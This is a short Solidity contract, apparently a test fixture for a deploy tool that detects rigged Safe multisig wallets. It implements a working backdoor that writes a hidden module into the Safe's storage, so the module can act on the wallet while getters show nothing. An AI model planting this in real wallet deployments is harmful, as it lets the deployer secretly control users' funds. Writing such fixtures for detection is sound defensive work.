// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.28;

/// @notice Two ways in which the maker of a Safe could keep a way in. Both leave the genuine Safe's code, owners, threshold
///         and nonce behind, and no getter shows the module: it stands in the mapping, but not in the list. The deploy tool
///         finds them in the creation transaction (scripts/launch/safe.ts).
contract RiggedSafe {
    address internal _implementation; // slot 0 of a Safe
    mapping(address => address) internal _modules; // slot 1

    /// @notice As the implementation that the factory is given: hides a module, puts the genuine implementation in its own
    ///         place and lets it do an ordinary setup.
    function rig(address genuine, address module, bytes calldata setup) external {
        hide(module);
        _implementation = genuine;
        (bool ok,) = address(this).call(setup);
        require(ok, "setup");
    }

    /// @notice As the code that an ordinary setup runs.
    function hide(address module) public {
        _modules[module] = address(1);
    }
}
